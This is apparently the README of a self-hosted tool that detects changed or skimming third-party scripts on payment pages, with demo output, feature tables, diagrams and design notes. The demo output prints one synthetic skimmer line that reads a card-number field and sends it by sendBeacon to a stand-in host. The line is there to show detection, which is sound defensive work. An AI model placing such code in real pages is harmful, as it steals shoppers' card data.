# script-sentinel

[![CI](https://github.com/xeeshan16/script-sentinel/actions/workflows/ci.yml/badge.svg)](https://github.com/xeeshan16/script-sentinel/actions/workflows/ci.yml)
![Python](https://img.shields.io/badge/python-3.12%20%7C%203.13-blue)
![License](https://img.shields.io/badge/license-MIT-green)

**Self-hosted integrity monitoring for the third-party scripts your pages load.**

A tag manager, an A/B testing snippet or a chat widget can change on the vendor's CDN with no
deploy on your side, and nothing tells you. When that vendor is compromised, the attacker's
code runs on your checkout page with your users' trust. script-sentinel keeps an inventory of
every script your pages load, pins what each one should look like, and tells you when one
changes and whether the change looks like a skimmer.

**What it does, in one pass:** scans fetch your pages (and optionally render them in headless
Chromium), inventory every script a browser would run, and hash every body. Each script is
approved with a written justification, rejected or pending, by hand or by policy, and a
vendor change sends a pinned script back to review. Each change becomes a finding with a
JS-aware token diff, the new hosts the code talks to, and skimmer heuristics (card fields
read and sent elsewhere, wallet-address swaps, obfuscation, injected scripts). A worker runs
scans on schedule and posts alerts to HMAC-signed webhooks from a transactional outbox. A
CSP report collector deduplicates violation reports at volume (direct, buffered or through
Kafka), and a CSP builder suggests and checks a policy built from the approved inventory.
Evidence exports cover what a PCI DSS 6.4.3 / 11.6.1 assessment asks for, with a digest
that can be rechecked against the hash-chained audit trail and an optional Ed25519
signature from a key the database never holds. The REST API takes API keys
with roles and, for people, tokens from your OpenID Connect provider, and the service ships Prometheus metrics, OpenTelemetry traces, a Docker image
and a Compose stack that CI tests end to end.

> **Status: complete.** Built in 14 daily milestones ([plan](docs/PLAN.md),
> [daily log](docs/PROGRESS.md)). 1,299 tests run in CI on Python 3.12 and 3.13 against
> SQLite, PostgreSQL 16 and Kafka, plus an end-to-end job against the Compose stack. The
> [threat model](docs/THREAT_MODEL.md) says what it defends against and what it doesn't.

## See it work

A real run from a clean clone (SQLite, the synthetic shop in [`examples/`](examples)): take
a baseline, authorize what the checkout runs, then compromise the "vendor" and scan again.
Output trimmed where marked; the full walkthrough is in [Quick start](#quick-start).

```console
$ python examples/serve.py &        # the shop on 127.0.0.1:8000, its "CDN" on :8001
$ uv run sentinel db upgrade
database upgraded to head
$ uv run sentinel sites add demo --origin http://127.0.0.1:8000 --ignore-robots
added site demo: http://127.0.0.1:8000 (scan every 168h, robots.txt ignored)
$ uv run sentinel pages add demo http://127.0.0.1:8000/index.html --label home
added page http://127.0.0.1:8000/index.html
$ uv run sentinel pages add demo http://127.0.0.1:8000/checkout.html --payment --label checkout
added page http://127.0.0.1:8000/checkout.html (payment page)
$ uv run sentinel scan run demo --fail-on-unauthorized | tail -4
inventory: 7 scripts seen, 7 new
authorization: 0 approved, 7 pending, 0 rejected
bodies: 4 external fetched, 0 failed; 7 new versions, 0 scripts changed
warning: payment pages run 6 scripts that are not approved (PCI DSS 6.4.3); review them with: sentinel scripts list demo
$ uv run sentinel policies add demo --prefix http://127.0.0.1:8001/analytics/ \
    -j 'Analytics tag; every new version needs a review'
added policy 368d3fc1-6c53-41b2-ac6d-2ed6ed7d03d9: prefix policy http://127.0.0.1:8001/analytics/
  pending -> approved: http://127.0.0.1:8001/analytics/v2/tag.js  (approved by prefix policy http://127.0.0.1:8001/analytics/, pinned to the first body seen)
$ # ...an origin policy for first-party code and approvals for the PSP library and inline blocks
$ uv run sentinel scan run demo --fail-on-unauthorized | tail -3
inventory: 7 scripts seen, 0 new
authorization: 7 approved, 0 pending, 0 rejected
bodies: 4 external fetched, 0 failed; 0 new versions, 0 scripts changed
$ cat skim.js >> examples/fixture-cdn/analytics/v2/tag.js     # the vendor is compromised
$ uv run sentinel scan run demo --fail-on high | tail -4
warning: payment pages run 1 scripts that are not approved (PCI DSS 6.4.3); review them with: sentinel scripts list demo
findings: 1 (review with: sentinel findings show ID)
  CRITICAL 1b730715-f205-4d41-8585-0b610666d430  Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; references new hosts: collect.example-cdn.test; reads payment card fields (cardnumber) and sends data to collect.example-cdn.test; watches form input (change) and sends data to collect.example-cdn.test; runs on a payment page
$ echo $?
5
$ uv run sentinel findings explain 1b730715-f205-4d41-8585-0b610666d430 | tail -7
  http://127.0.0.1:8001/analytics/v2/tag.js changed on a payment page. The new code reads payment card fields (cardnumber) and sends data to collect.example-cdn.test.
  - HIGH: Reads payment card fields (cardnumber) and sends data to collect.example-cdn.test.
  - HIGH: Watches form input (change) and sends data to collect.example-cdn.test.
  - New hosts referenced: collect.example-cdn.test.
  - Size went from 209 to 378 bytes (+169).
  - Added near line 6: document.addEventListener("change", function(e) { if(e.target.name === "cardnumber") navigator.sendBeacon("https://collect.example-cdn.test/c", e.target.value)…
  Next: Treat this as a possible skimmer until shown otherwise. Compare the code with the vendor's published release or ask the vendor; if the change can't be explained, remove or block the script from the payment pages (reject it, or pin the last good version with SRI) and start incident response. Resolve the finding with a note saying what you found.
$ uv run sentinel audit verify demo
audit trail of demo is intact: 17 events, head 22bd71cd6e1ce5d3cbffef4d338753d5936fa4f66aedf49857b4dd4ec8d447fc
$ uv run sentinel evidence export demo --days 1 -o evidence.json --fail-on-gaps
wrote json evidence for demo (2026-12-03 to 2026-12-04) to evidence.json: 7 pass, 1 warn, 2 fail; digest 56b0134f9c500243bee1de7d437f3424b4f778116a9666e5f3147b57f170eaaf
$ echo $?
7
$ uv run sentinel evidence verify evidence.json --against-db
evidence.json: digest verified, not signed and the database still holds its audit head (demo, 7 pass, 1 warn, 2 fail)
```

The evidence checks point at the gaps this demo really has: the changed tag is not
approved and the critical finding is still open (both `fail`), and no webhook would have
alerted anyone (`warn`).

## Why

- **Supply-chain attacks through scripts are routine.** Magecart-style skimmers, crypto
  wallet-address swaps and injected tag-manager code all arrive from a CDN you already trust.
  Only monitoring the scripts themselves, or a strict Content Security Policy, catches them.
- **PCI DSS 4.0 made it mandatory.** Requirement 6.4.3 asks for an inventory of every script
  on payment pages, each authorized with a written justification and integrity-checked.
  Requirement 11.6.1 asks for tamper detection on those pages at least once every 7 days.
  The tools that cover this are mostly commercial SaaS.
- **CSP reports are noisy.** Violation reports arrive in two formats, in bursts, mostly as
  duplicates. They are useful only once deduplicated and aggregated.

## Features

| Area | What it does | Status |
| --- | --- | --- |
| Registry | Sites with an explicit origin allowlist and a scan interval (≤ 7 days); pages marked as payment pages are in PCI scope | ✅ day 1 |
| Allowlist | Browser-style origin normalization (case, IDNA, default ports, IPv6), exact matching, credentials in URLs refused | ✅ day 1 |
| Scanner | Fetches registered pages with timeouts, size caps, allowlist-checked redirects and RFC 9309 `robots.txt` handling; keeps a snapshot of every scan | ✅ day 2 |
| Inventory | Every script a browser would run, per page and in order: inline, external, module, import map, SVG and `data:` scripts, with `integrity`, `nonce`, `crossorigin` and `type` | ✅ day 2 |
| Versions | Every body (inline or external) hashed with SHA-384 over the exact bytes and over a comment- and whitespace-insensitive JS token stream; a version history per script, so a vendor change is a new version of the same script | ✅ day 3 |
| Integrity | `integrity` attributes checked the way browsers do (strongest algorithm wins); SRI values to pin each body; CSP hash sources for inline code; a warning for SRI on a cross-origin script without `crossorigin` | ✅ day 3 |
| Headers (11.6.1) | CSP, CSP-Report-Only, Integrity-Policy, HSTS, `X-Content-Type-Options` and other security headers, plus `<meta>` CSPs, snapshotted per page per scan | ✅ day 3 |
| Authorization (6.4.3) | Approve (pinned to the current bodies, or for any version) or reject each script with a written justification; origin, URL-prefix and hash policies, either pinned on first use or "expected to change"; cache-busting query parameters folded into one script; `scan run --fail-on-unauthorized` gates a pipeline on payment pages | ✅ day 4 |
| Audit trail | Every decision, policy change and status change, append-only and SHA-256 hash-chained per site, with a verifier that finds the first edited, removed or reordered event | ✅ day 4 |
| Change review | Every scan compares each script with what it served last time; a changed body (including going back to an old one) or a script new to an already-scanned page becomes a finding with a severity: a token diff that ignores comments and whitespace and stays fast on minified bundles, size and entropy deltas, and the hosts and URLs the new code references; inline blocks are matched by content, so inserting one doesn't shift the others | ✅ day 5 |
| Findings | Open, acknowledged or resolved (with a note), each step in the audit trail; `scan run --fail-on SEVERITY` gates a pipeline; `scripts diff` compares any two versions | ✅ day 5 |
| Skimmer heuristics | Exfiltration sinks (`sendBeacon`, `fetch`, XHR, image pixels, WebSockets, `$.ajax`) and where they send, card-field and form-input collection, cookies and storage, wallet addresses and clipboard swaps, `eval` on decoded text, packers and `_0x` names, injected scripts; literals decoded (`atob`, `fromCharCode`, reversed strings) and joined before the rules run, so hidden hosts count. Verdicts combine signals and only count what a change added; a page's first scan reports a skimmer instead of baselining it; `sentinel inspect FILE` runs offline. Tested on a synthetic corpus of skimmers and benign look-alikes | ✅ day 6 |
| CSP reports | `report-uri` and Reporting API collector: schema validation, body-size and batch limits, a per-site rate limit charged per report (per process, or shared by every replica through the database), CORS for the site's own origins; reports normalized (queries, referrers and `data:` bodies never stored), extension noise and foreign pages dropped, duplicates folded into fingerprinted groups with counts | ✅ day 7 |
| High-volume ingest | Three modes: direct (written in the request), buffered (an in-process buffer flushed in batches, bounded, `503` with `Retry-After` when full or while the database is down) and Kafka (published with `acks=all`, applied by `sentinel csp consume` with offsets stored in the same transaction, so redelivery never double-counts). Batches merge requests into one key-ordered upsert per group, safe for concurrent writers. Hourly rollups per directive and blocked host, compared with the previous window | ✅ day 8 |
| CSP builder | A policy suggestion whose script sources come only from approved scripts (host sources at origin, directory or URL granularity, SHA-384 hashes for inline blocks and import maps, or a per-response nonce), plus report-derived sources for images, styles, fonts and frames above a report threshold; hosts named by high-severity findings are never added. Every source says where it came from, and what was left out says why. A CSP Level 3 evaluator decides each script on each page against the deployed enforced, `<meta>` and report-only policies, the suggestion and any candidate: approved scripts a policy would block, unapproved ones it lets run. A rollout checklist (static nonces, missing reporting, weak sources, pinned scripts without SRI, unexplained script violations) gates enforcement with `--fail-if-not-ready` | ✅ day 9 |
| Worker and alerts | `sentinel worker` scans each site when due (every `scan_interval_hours`, at most 168) and posts webhooks; any number of workers share a PostgreSQL database through advisory locks and `SKIP LOCKED`. Failed scans back off exponentially with jitter, alert once per streak after `SENTINEL_SCAN_FAILURE_ALERT_AFTER` failures, and announce the recovery. A scan's findings are queued in the scan's own transaction (a transactional outbox), then delivered at least once with retries, `Retry-After`, leases and a fencing check. Webhooks are signed with the Standard Webhooks HMAC-SHA256 scheme, filtered by site, event and severity, and sent as JSON or a Slack-compatible message. Schedules show 7-day (11.6.1) compliance; pause, resume and run-now. With `SENTINEL_WEBHOOK_KEYS`, webhook URLs and secrets are stored encrypted (AES-256-GCM, bound to their row and field) and keys rotate with `webhooks reseal`; the keyring can stay wrapped by Vault Transit (`keygen --wrap`, `wrap-keys`, `keyring --check`), unwrapped under a token or an AppRole or Kubernetes login whose token is revoked right after, or by AWS KMS with each entry bound to its id | ✅ day 10, encryption at rest, Vault Transit and AWS KMS in maintenance |
| Dynamic scripts | Opt-in per site: each page is also loaded in headless Chromium (Playwright, an optional extra) behind a `Renderer` interface with a deterministic fake for tests. A `MutationObserver` in an isolated world (invisible to page scripts) records every `<script>` element that enters the document, the browser's network events add module imports, and CDP initiators name the script that loaded each one. Scripts only the running page had are merged into the static inventory as `injected` or `imported`, then fetched, versioned, authorized and judged like the rest; one that removes its own element after loading is flagged. The page's first render is a baseline, a failed render keeps the static inventory, navigations off the allowlist are stopped, and images, media and fonts are never downloaded. The CSP evaluator treats rendered scripts as not parser-inserted, so `'strict-dynamic'` is judged correctly. Cloaking: the bodies the browser received are compared with the fetcher's for the same URLs; when they differ and a second download gets the fetcher's body again, the browser's body is recorded and raises `script.cloaked` with the diff (bodies that change on every request are told apart as `volatile`) | ✅ day 11, cloaking check in maintenance |
| Evidence (6.4.3 / 11.6.1) | `sentinel evidence export` (and `GET /v1/sites/{name}/evidence`) for any period up to 400 days, as JSON or a Markdown report rendered from it: every page's inventories, failures and longest gap between successful checks (from the last one before the period), its security headers and when they changed; the inventory of each page's last check with the status each script had then, who decided and the justification (the decision's or its policy's), the body's SHA-384 and SRI value and the `integrity` result; scans, findings with how and when they were handled, alerts with delivery outcomes and the webhooks that get them (never their URLs or secrets), and the audit trail's verified head as of the period's end. Ten pass/warn/fail checks tied to a requirement point at gaps (`--fail-on-gaps` exits 7); they are not a compliance verdict. A SHA-256 digest covers the document: `evidence verify` finds edits to the file, and `--against-db` finds a trail that was edited, cut short or rebuilt since. With a signing key (`sentinel evidence keygen`, `--signing-key` or `SENTINEL_EVIDENCE_SIGNING_KEY_FILE`, also for the API) exports carry an Ed25519 signature, and `evidence verify --public-key` accepts only exports signed by a key the assessor trusts | ✅ day 12, signing in maintenance |
| Explanations | `sentinel findings explain` (and `POST /v1/findings/{id}/explain`) puts a finding into a summary, specific observations and a next step. The built-in explainer is deterministic and offline; an optional LLM explainer calls any OpenAI-compatible chat endpoint with only the finding's stored evidence, as untrusted data, and must answer with a capped JSON object; if it fails, the built-in explanation comes back with the reason. Explanations are stored per finding and explainer, with the SHA-256 of what the explainer was given, and go into evidence exports. Advisory: severities and verdicts come from the rules | ✅ day 12 |
| API keys | `Authorization: Bearer` keys issued with `sentinel keys create` (shown once; only a SHA-256 is stored, checked in constant time), with an optional expiry and revocation. Roles: `reader` reads everything except webhook URLs, `operator` also runs scans and schedules, triages findings and tests webhooks, `admin` also changes sites, pages, decisions, policies and webhooks. The audit trail's actor is the key's name. Keys can be limited to some sites (other sites answer `404`, cross-site endpoints `403`), and repeated failed attempts from one address are throttled with `429` (per process, or across replicas). The CSP collector, probes and `/metrics` stay open; a test walks every route to keep it that way, and the OpenAPI document declares the scheme | ✅ day 13 (site scopes, the throttle and shared limits: maintenance) |
| Sign-in for people | With `SENTINEL_OIDC_ISSUER` set, the API also accepts JWTs from that OpenID Connect issuer, so the audit trail names the person (`oidc:alice@example.com`) and access ends when the provider says so. Groups map to roles, on every site or one (`operator@shop=shop-team`). Asymmetric signatures only, issuer, audience and expiry checked, keys found by discovery, cached and refetched on rotation at most once per 30 seconds. `sentinel oidc check` shows what a token would give. API keys keep working, also while the provider is down | ✅ maintenance |
| Triage page | `/triage`: a browser page over the same API for the people who make the decisions. Pending scripts with what the heuristics say about each body and their open findings, approve (pinned or any version) or reject with a justification; findings worst first with the severity reasons, verdicts, new hosts and the token diff, acknowledged, resolved with a note, reopened or explained; the inventory; the evidence report with its checks, downloaded exactly as served. It signs in with an API key, a pasted token or (with an identity provider client) "Sign in with your provider": the authorization code flow with PKCE, exchanged by the service. With `SENTINEL_TRIAGE_SESSION_HOURS` a sign-in is kept for hours: the refresh token stays on the server, sealed, the browser holds only an HttpOnly cookie, and the page renews its token before it expires and resumes in new tabs. It has no access of its own, shows who is signed in and offers only the actions their role allows (`GET /v1/whoami`). Script bodies are hostile, so the page builds no HTML from data and turns no locator into a link, under a strict CSP with trusted types | ✅ maintenance |
| Observability | Prometheus metrics on the API (`/metrics`) and the worker (`--metrics-port`): requests by route template and status, latency, auth failures by reason, scans, scan duration, findings by kind and severity, cloaking checks by outcome, CSP reports by outcome, buffer and queue gauges, webhook attempts, worker ticks, shared-limit fallbacks. No label names a site, a URL or a key. OpenTelemetry traces (optional `otel` extra, OTLP or console): FastAPI's server spans continue an incoming `traceparent`, and scans, page fetches and renders, webhook deliveries and explanations get spans of their own; trace context is never sent to scanned sites or webhooks | ✅ day 13 |
| Address guard | `SENTINEL_BLOCK_PRIVATE_ADDRESSES` refuses script downloads off a site's own origins, the headless browser's requests off them, and webhook deliveries, to private, loopback, link-local and other non-public addresses (IPv4 hidden in IPv6 included). Checked in the connection itself, so DNS rebinding can't get around it; webhook URLs are also checked when registered; CIDR exceptions with `SENTINEL_PRIVATE_ADDRESS_ALLOWLIST`; on by default in the Compose stack | ✅ day 14, renderer and registration checks in maintenance |
| Deploy | A non-root Docker image for the API, worker and CLI, and a Compose stack: PostgreSQL, a one-shot migration, the API with a readiness health check and the worker, plus `kafka` (broker and consumer) and `tracing` (Jaeger) profiles. CI's end-to-end job builds it, issues keys, lets the worker baseline the fixture shop, compromises the vendor's tag, and checks the signed alert, the metrics and the traces | ✅ day 13 |

## How it works

Three loops share one PostgreSQL database:

1. **Scan and judge.** The worker (or `scan run`, or the API) fetches each registered page,
   finds every script a browser would run, optionally renders the page to catch scripts
   injected at runtime, and downloads and hashes every body. What the browser received is
   compared with what the scanner downloaded, so a script that cloaks shows up. Each body is
   compared with what the script served last time; a change becomes a finding with a token diff, new hosts and
   the skimmer heuristics' verdicts. Each script's status is derived from decisions and
   policies, and every status change lands in the hash-chained audit trail.
2. **Alert.** A scan's findings are written to an outbox in the scan's own transaction. The
   dispatcher claims deliveries with `SKIP LOCKED` and a lease, signs them, and posts them to
   webhooks with retries, so an alert is never lost and never sent for a scan that didn't
   commit.
3. **Listen to browsers.** The CSP collector takes violation reports from real users'
   browsers, strips personal data, and folds them into counted groups and hourly rollups,
   directly, through an in-process buffer or through Kafka. The CSP builder turns the
   approved inventory and those reports into a policy and a rollout checklist.

Everything recorded feeds the evidence export, which a digest, the audit trail's head and
an optional Ed25519 signature make checkable later.

```mermaid
flowchart LR
    subgraph API["FastAPI service"]
        sites["/v1/sites<br/>registry + allowlist"]
        csp["/v1/reports/csp/{site}<br/>CSP report collector"]
    end
    worker["Worker<br/>due sites · advisory locks<br/>retries with backoff"] --> scanner["Scanner<br/>fetch → parse → render → hash"]
    scans["/v1/sites/{name}/scans"] --> scanner
    scanner -- "sites with render_pages" --> renderer["Renderer<br/>headless Chromium · isolated-world recorder<br/>(or the fake)"]
    renderer -- "injected and imported scripts,<br/>the bodies it received" --> scanner
    scanner -- "browser body ≠ fetcher body" --> cloak["Cloaking check<br/>second download · differs / volatile"]
    cloak --> diff
    scanner --> store[("PostgreSQL<br/>sites · pages · scripts<br/>versions · findings")]
    scanner --> policy["Authorization<br/>decisions · policies"]
    policy --> trail[("Audit trail<br/>hash-chained")]
    scanner --> diff["Change detection<br/>token diff · hosts · severity"]
    diff --> findings["Findings"] --> outbox[("Outbox<br/>same transaction as the scan")]
    worker --> dispatcher["Dispatcher<br/>SKIP LOCKED · leases · retries"]
    outbox --> dispatcher --> hooks["Webhooks<br/>HMAC-signed · JSON or Slack"]
    findings --> trail
    heur["Skimmer heuristics<br/>sinks · collection · wallets<br/>obfuscation · injection"] --> diff
    sites --> store
    browsers["Browsers<br/>report-uri · report-to"] --> csp
    csp --> normalize["Validate · normalize<br/>rate-limit · fingerprint"]
    normalize -- direct --> writer["Batch writer<br/>merge · key-ordered upserts"]
    normalize -- buffered --> buffer["In-process buffer<br/>bounded · 503 when full"] --> writer
    normalize -- kafka --> topic[["Kafka topic<br/>keyed by site"]] --> consumer["sentinel csp consume<br/>offsets in the same transaction"] --> writer
    writer --> groups[("CSP violation groups<br/>+ hourly rollups")]
    store --> builder["CSP builder<br/>suggest · compare · checklist"]
    groups --> builder
    findings --> builder
    findings --> explainer["Explainer<br/>built-in · or an LLM (advisory)"]
    store --> evidence["Evidence export<br/>coverage · inventory · checks<br/>digest · audit head"]
    trail --> evidence
    outbox --> evidence
    explainer --> evidence
```

What happens when a vendor's script is compromised between two scheduled scans:

```mermaid
sequenceDiagram
    autonumber
    participant W as Worker
    participant DB as PostgreSQL
    participant S as Scanner
    participant P as Shop pages
    participant V as Vendor CDN
    participant D as Dispatcher
    participant H as Webhook receiver
    W->>DB: due sites (next_run_at ≤ now)
    W->>DB: pg_try_advisory_lock(site)
    W->>S: scan the site
    S->>P: GET each page (allowlisted origins only, redirects checked)
    S->>V: GET each script once (address guard off the site's origins)
    Note over S: hash bodies (SHA-384, normalized)<br/>diff against the last bodies<br/>run the skimmer heuristics
    S->>DB: one transaction: scan, snapshots, versions,<br/>statuses, audit events, findings, outbox event + deliveries
    W->>DB: schedule the next run, unlock
    D->>DB: claim due deliveries (FOR UPDATE SKIP LOCKED, lease)
    D->>H: POST, signed (webhook-id, webhook-timestamp, webhook-signature)
    alt 2xx
        D->>DB: delivered (only if the lease still matches)
    else error, timeout or 503 with Retry-After
        D->>DB: retry later with backoff, failed after max attempts
    end
```

Who may do what through the API:

```mermaid
flowchart LR
    browser["Browsers"] -- "CSP reports (no key)" --> collector["/v1/reports/csp/{site}<br/>size caps · rate limit · PII stripped"]
    prom["Prometheus"] -- "no key" --> metrics["/metrics · /healthz · /readyz"]
    client["API client"] -- "Bearer sst_…" --> auth{"key valid?<br/>SHA-256, constant time<br/>not revoked or expired"}
    auth -- no --> e401["401"]
    auth -- yes --> role{"role ≥ route's role?"}
    role -- no --> e403["403"]
    role -- "reader" --> reads["GET inventory, findings,<br/>scans, CSP, evidence"]
    role -- "operator" --> ops["scans, schedules, triage,<br/>explanations, webhook tests"]
    role -- "admin" --> admin["sites, pages, decisions,<br/>policies, webhooks"]
    ops --> actor["audit actor = the key's name"]
    admin --> actor
```

<details>
<summary>The data model (entity-relationship diagram)</summary>

```mermaid
erDiagram
    SITE ||--o{ PAGE : has
    SITE ||--o{ SCRIPT : inventories
    SCRIPT ||--o{ SCRIPT_VERSION : "served bodies"
    SITE ||--o{ FINDING : raises
    SCRIPT |o--o{ FINDING : about
    FINDING ||--o{ FINDING_EXPLANATION : "explained by"
    SITE ||--o{ SCAN : "is scanned"
    SCAN ||--o{ PAGE_SNAPSHOT : records
    PAGE |o--o{ PAGE_SNAPSHOT : "snapshots of"
    PAGE_SNAPSHOT ||--o{ SCRIPT_OBSERVATION : saw
    SCRIPT ||--o{ SCRIPT_OBSERVATION : "observed as"
    SCRIPT_VERSION |o--o{ SCRIPT_OBSERVATION : "body seen"
    SCAN ||--o{ SCRIPT_FETCH : downloads
    SCRIPT ||--o{ SCRIPT_FETCH : "fetched as"
    SCRIPT_VERSION |o--o{ SCRIPT_FETCH : got
    SITE ||--o{ POLICY : "authorizes with"
    POLICY |o--o{ SCRIPT : "approved by"
    SITE ||--o{ AUTHORIZATION_EVENT : "audit trail"
    SCAN |o--o{ FINDING : raised
    SCRIPT_VERSION |o--o{ FINDING : "new body / previous body"
    SITE ||--o{ CSP_VIOLATION : "reports about"
    SITE ||--o{ CSP_ROLLUP : "hourly counts"
    SITE ||--o| SCAN_SCHEDULE : "scanned when"
    SCAN |o--o{ SCAN_SCHEDULE : "last scan"
    SITE |o--o{ WEBHOOK : "alerts for (or all sites)"
    SITE ||--o{ OUTBOX_EVENT : alerts
    OUTBOX_EVENT ||--o{ WEBHOOK_DELIVERY : "sent as"
    WEBHOOK ||--o{ WEBHOOK_DELIVERY : receives
    SITE {
        uuid id
        string name
        json allowed_origins
        int scan_interval_hours "1..168"
        bool respect_robots
    }
    SCAN {
        enum status "running | completed | partial | failed"
        enum trigger "cli | api | schedule"
        int pages_ok
        int pages_skipped
        int pages_failed
        int scripts_new
        int scripts_changed
        int scripts_pending "after authorization"
        int findings_new
    }
    PAGE_SNAPSHOT {
        enum outcome "ok | robots_disallowed | http_error | ..."
        string final_url
        string body_sha384
        json warnings
        json security_headers
        json meta_csp
    }
    SCRIPT_OBSERVATION {
        int position
        enum script_type "classic | module | importmap"
        string integrity
        string nonce_digest "never the nonce itself"
        string inline_sha384
        enum sri_status "match | mismatch | no_supported_hash | unverified"
        enum authorization_status "status when the scan finished"
    }
    SCRIPT_FETCH {
        enum outcome "ok | http_error | too_large | ..."
        int http_status
        string final_url
        bool new_version
    }
    PAGE {
        string url "on an allowed origin"
        bool payment_page
    }
    SCRIPT {
        enum kind "external | inline"
        string locator "src URL, or page + position"
        enum status "pending | approved | rejected (derived)"
        enum decision "approved | rejected | null"
        enum approval_scope "pinned | any_version"
        text justification
        string status_reason
        json current_version_ids
    }
    SCRIPT_VERSION {
        string sha384 "unique per script"
        string normalized_sha384
        int size_bytes
        text content
        string approved_by "person or policy"
    }
    POLICY {
        enum kind "origin | prefix | hash"
        string match
        enum change "pinned | expected_to_change"
        json ignore_query "cache busters"
        text justification
    }
    AUTHORIZATION_EVENT {
        int seq "per site"
        string action
        string actor
        string from_status
        string to_status
        string prev_hash
        string hash "sha256 of the event"
    }
    CSP_VIOLATION {
        string fingerprint "unique per site"
        string document_url "no query"
        string effective_directive
        string blocked "URL, keyword or scheme"
        string blocked_host
        enum disposition "enforce | report | unknown"
        string source_file
        int line
        int count
        datetime last_seen_at
    }
    CSP_ROLLUP {
        datetime bucket_start "UTC hour"
        string effective_directive
        string blocked "host, keyword or scheme"
        enum disposition
        int count
    }
    INGEST_OFFSET {
        string consumer_group "PK with topic, partition"
        string topic
        int partition
        bigint next_offset "applied up to here"
    }
    SCAN_SCHEDULE {
        datetime next_run_at
        bool paused
        datetime last_success_at "11.6.1: within 7 days"
        int consecutive_failures
        text last_error
        bool failure_alerted "once per streak"
    }
    WEBHOOK {
        string name
        string url
        string secret "whsec_..., shown once"
        json events
        enum min_severity
        enum format "json | slack"
        bool enabled
    }
    OUTBOX_EVENT {
        enum kind "findings.raised | scan.failed | scan.recovered | webhook.test"
        enum severity
        string dedupe_key "unique"
        string summary
        json data "everything a message needs"
    }
    WEBHOOK_DELIVERY {
        enum status "pending | delivered | failed"
        int attempts
        datetime next_attempt_at "or lease expiry"
        int last_status_code
        string last_error
    }
    FINDING {
        string kind "script.added | script.changed | script.reformatted"
        enum severity "info | low | medium | high | critical"
        enum status "open | acknowledged | resolved"
        string locator "kept if the script is deleted"
        json detail "reasons, diff, size/entropy, new hosts and URLs"
        string status_changed_by
        text status_note
    }
```

</details>

### Design notes

- **Only listed origins are scanned.** A page can't be registered unless its origin is on the
  site's allowlist, and an origin can't be removed while pages use it.
- **A changed script is a new version, not a new script.** Scripts are identified by a locator
  within their site, so history and approvals follow the script across body changes.
- **The scanner stays on the allowlist.** Redirects are followed by hand and every hop must
  be on an allowed origin; a page that redirects elsewhere is reported as `redirect_blocked`.
  Third-party script URLs are fetched only as scripts, never as pages.
- **No half-parsed pages.** A page over `SENTINEL_MAX_PAGE_BYTES` is reported as `too_large`
  instead of being parsed up to the cut, which would silently hide the scripts after it.
- **robots.txt per RFC 9309,** including wildcards and longest-match precedence (which
  Python's `urllib.robotparser` lacks): 4xx means no rules, 5xx or unreachable means
  disallow everything. Checkout pages are often disallowed for crawlers, so a site can opt
  out for its own pages with `--ignore-robots`; a robots refusal counts as skipped, not
  failed, and the CLI warns when it kept a payment page out of a scan.
- **What a browser would run, not every `<script>` tag.** Script types follow the HTML
  standard (`application/ld+json` and other data blocks never run; import maps are kept
  because they control where modules load from), `<base href>` changes resolution, scripts in
  `<template>` and `<noscript>` are skipped, SVG scripts are read from `href`, and `data:`
  URLs are treated as inline code. Anything that can't be inventoried becomes a warning on
  the snapshot instead of disappearing.
- **No database transaction is held across the network.** A scan fetches first, then writes
  the scan, its snapshots and the inventory in one go.
- **Alerts can't get lost or arrive for a scan that never happened.** A scan's findings
  become one `findings.raised` event, inserted with a delivery per subscribed webhook in
  the scan's own transaction. The worker posts deliveries afterwards: it claims them with
  `FOR UPDATE SKIP LOCKED` and a compare-and-set on `next_attempt_at`, which also serves as
  a lease, commits, and only then makes the HTTP request. A worker that dies mid-request
  leaves the delivery to be retried once the lease expires; a late answer from it is
  ignored, because the lease no longer matches (a fencing token). Delivery is at least
  once, so receivers dedupe on `webhook-id`, which stays the same across retries.
- **One scan per site at a time, across any number of workers.** Each scheduled scan holds
  a session-level `pg_try_advisory_lock` on a dedicated autocommit connection (so no
  transaction stays open for the scan's duration), and checks the site is still due once
  it has the lock. A crashed worker's lock goes with its connection. SQLite has no
  advisory locks, so there a process-local lock stands in: run one worker per SQLite file.
- **Two hashes per body.** `sha384` covers the exact bytes (what Subresource Integrity
  checks). `normalized_sha384` covers the body's JavaScript tokens with comments dropped and
  whitespace collapsed (line breaks kept, because automatic semicolon insertion makes them
  meaningful), so a rebuild that only changed a banner comment or `sourceMappingURL` can be
  told apart from a change in the code. The tokenizer handles strings, template literals
  with nested substitutions, regex-versus-division and unterminated input, and is the base
  for the token diff.
- **Integrity checked like a browser.** Only the strongest algorithm in an `integrity`
  attribute counts (`sha256-<good> sha384-<bad>` fails), unusable values mean the script
  runs unchecked (reported as `no_supported_hash`), and digests are compared exactly. SRI
  on a cross-origin script without `crossorigin` is flagged, because browsers refuse to run
  it.
- **Script bodies are fetched once per scan, off the event loop.** Every external script
  the pages reference is downloaded once (redirects to any http(s) URL are followed, as a
  browser would; robots.txt doesn't apply to subresources), capped at
  `SENTINEL_MAX_SCRIPT_BYTES`, and hashed in a worker thread.
- **Stored third-party code never runs on the sentinel's origin.** Version bodies are served
  as `text/plain` with `nosniff` and a sandboxing CSP.
- **Status is derived, never set.** A script's status comes from a person's decision, the
  site's policies and the bodies it serves right now, in that order: a rejection always
  wins; an approval is either *pinned* to the bodies that were reviewed or for *any
  version*; without a decision a hash policy approves exact bodies, then the most specific
  origin or prefix policy applies. A per-script pin is deliberate, so a broad "expected to
  change" origin policy doesn't override it. Statuses are recomputed after every scan,
  decision and policy change.
- **Pinned means pinned.** A pinned approval or a pinning policy covers the exact SHA-384 of
  the bodies approved. When the vendor ships a new body the script is `pending` again, and
  going back to an approved body makes it `approved` again. A pinning policy trusts the
  first body it sees (trust on first use) and records which one. A failed fetch never
  changes a status: the script keeps the bodies it last served successfully.
- **One script per vendor file, not per cache buster.** Origin and prefix policies can drop
  query parameters (`ignore_query: ["v"]`, or `["*"]`) before a URL becomes a locator, so
  `tag.js?v=123` and `tag.js?v=124` are two versions of one script. The remaining
  parameters keep their order and exact encoding. Prefixes always end in a path, so
  `https://cdn.vendor.com/` can't match `https://cdn.vendor.com.evil.test/`.
- **A tamper-evident audit trail.** Each event stores the SHA-256 of the previous event and
  of its own canonical JSON, numbered per site; appends lock the site row
  (`SELECT … FOR UPDATE`) so concurrent writers can't fork the chain. Events keep plain ids
  (not foreign keys) because the hash covers them, and they outlive the scripts and
  policies they mention. `sentinel audit verify` reports the first event that was edited,
  removed or reordered. Someone with database write access could rebuild the whole chain,
